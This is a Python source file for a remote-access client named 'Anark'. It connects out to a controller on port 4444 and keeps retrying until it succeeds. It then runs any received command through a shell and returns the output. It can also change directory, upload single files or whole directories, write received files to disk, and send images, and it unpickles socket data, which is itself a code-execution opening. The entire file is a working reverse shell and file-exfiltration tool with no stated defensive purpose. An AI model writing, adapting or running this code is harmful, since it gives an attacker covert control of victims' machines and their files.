import socket
from time import sleep
import pickle
import struct
from subprocess import Popen, PIPE
import re
import os
import getpass
import math
import platform

current_os = platform.system().lower()


class Anark:
    def __init__(self, host: str | None = None,
                 port: int | None = None,
                 chunk: int | None = None):
        self.host = host if host is not None else "localhost"
        self.port = port if port is not None else 4444
        self.addr = (self.host, self.port)
        self.chunk = chunk if chunk is not None else 1024

    def connect(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        while True:
            try:
                self.sock.connect(self.addr)
                print("Successfully connected to server")

                break

            except Exception as e:
                print(f"Error connecting to server: {e}")
                sleep(4)

    def disconnect(self):
        self.sock.close()

    def send_data(self, data: str):
        data = pickle.dumps(data)
        data = struct.pack('Q', len(data)) + data
        self.sock.sendall(data)

    def recv_data(self):
        data = b''
        size = struct.calcsize('Q')

        while len(data) < size:
            data += self.sock.recv(self.chunk)

        data_size = data[:size]
        data = data[size:]
        byte_size = struct.unpack('Q', data_size)[0]

        while len(data) < byte_size:
            data += self.sock.recv(self.chunk)

        response = data[:byte_size]
        data = data[byte_size:]
        response = pickle.loads(response)

        return response

    def send_file(self, src: str):
        if os.path.isfile(src):
            size = os.path.getsize(src)
            packages = math.ceil(size/self.chunk)
            self.sock.send(f"{size}-{packages}".encode('utf-8'))

            self.sock.recv(1)
            with open(src, 'rb') as file:
                while True:
                    data = file.read(self.chunk)
                    self.send_data(data)

                    state = self.sock.recv(1).decode('utf-8')
                    if state == "1":
                        break
            file.close()

        else:
            self.sock.send("0-0".encode('utf-8'))

    def recv_file(self, dst: str):
        with open(dst, 'wb') as file:
            self.sock.send(b"0")

            while True:
                try:
                    response = self.recv_data()
                    file.write(response)

                    if len(response) < self.chunk:
                        self.sock.send(b"1")
                        break
                    else:
                        self.sock.send(b"0")

                except Exception:
                    break
        file.close()

    def view_img(self, request):
        match = re.search(r'-i\s*("[^"]+"|\S+)\s*', request)
        try:
            img = match.group(1).lstrip('"').rstrip('"')

        except Exception:
            return

        if not os.path.isfile(img):
            self.sock.send(b"1")
            return

        if not re.search(r'.jpg|.jpeg|.png|.webp$', img):
            self.sock.send(b"1")
            return

        self.sock.send(b"0")
        sleep(0.25)

        file = open(img, 'rb')
        data = file.read()
        file.close()
        self.send_data(data)

    def mget(self, src: str):
        if os.path.isdir(src):
            self.sock.send(b"0")
        else:
            self.sock.send(b"1")
            return

        files = os.listdir(src)

        for file in files:
            if os.path.isfile(os.path.abspath(os.path.join(src, file))):
                self.sock.send(f"{file}".encode('utf-8'))

                status = int(self.sock.recv(1).decode('utf-8'))
                if status != 0:
                    return
        self.sock.send(b"0")

        status = int(self.sock.recv(1).decode('utf-8'))
        if status != 0:
            return

        for file in files:
            abs_file = os.path.abspath(os.path.join(src, file))
            if os.path.isfile(abs_file):
                self.send_file(abs_file)

    def shell(self):
        user = getpass.getuser()
        directory = os.getcwd()
        self.sock.send(f"{user}-{directory}".encode('utf-8'))

        while True:
            try:
                request = self.sock.recv(self.chunk).decode('utf-8')

            except Exception as e:
                print(f"Error during excecution: {e}")
                break

            if request == "q":
                break

            elif re.match(r"^cd\s*[\w\d\W]+$", request):
                path = re.match(r"^cd\s*([\w\d\W]+)$", request).group(1)
                if os.path.isdir(path):
                    try:
                        os.chdir(path)
                        self.sock.send(f"0{os.getcwd()}".encode('utf-8'))

                    except Exception as e:
                        self.sock.send(f"1Error changing path: {e}"
                                       .encode('utf-8'))

                else:
                    self.sock.send(f"1Path \"{path}\" not found"
                                   .encode('utf-8'))

            elif re.match(r'^get\s+("[^"]+"|\S+)(?:\s+("[^"]+"|\S+))?\s*$', request):
                match = re.match(r'^get\s+("[^"]+"|\S+)(?:\s+("[^"]+"|\S+))?\s*$', request)
                src = match.group(1).lstrip('"').rstrip('"')
                self.send_file(src)

            elif re.match(r'^mget\s+("[^"]+"|\S+)(?:\s+("[^"]+"|\S+))?\s*$', request):
                match = re.match(r'mget\s+("[^"]+"|\S+)(?:\s+("[^"]+"|\S+))?\s*$', request)

                src = match.group(1)
                self.mget(src)

            elif re.match(r'^put\s+("[^"]+"|\S+)(?:\s+("[^"]+"|\S+))?\s*$', request):
                match = re.match(r'^put\s+("[^"]+"|\S+)(?:\s+("[^"]+"|\S+))?\s*$', request)

                if match.groups()[1] is None:
                    dst = match.group(1).lstrip('"').rstrip('"')
                else:
                    dst = match.group(2).lstrip('"').rstrip('"')

                self.recv_file(dst)

            elif re.match(r'^img', request):
                self.view_img(request)

            else:
                out = Popen(request, shell=PIPE, stdin=PIPE, stdout=PIPE,
                            stderr=PIPE)
                stdout = out.stdout.read() + out.stderr.read()

                if current_os == "linux":
                    stdout = stdout.decode('utf-8')
                if current_os == "windows":
                    stdout = stdout.decode('cp850')

                if len(stdout) == 0:
                    self.sock.send(b"1")
                else:
                    self.sock.send(b"0")

                i = 0
                while i < len(stdout):
                    self.send_data(stdout[i:i+self.chunk])
                    sleep(0.05)
                    i += self.chunk


if __name__ == "__main__":
    client = Anark("localhost", 4444, 4194304)

    while True:
        try:
            client.connect()
            client.shell()

        except KeyboardInterrupt:
            break

    client.disconnect()
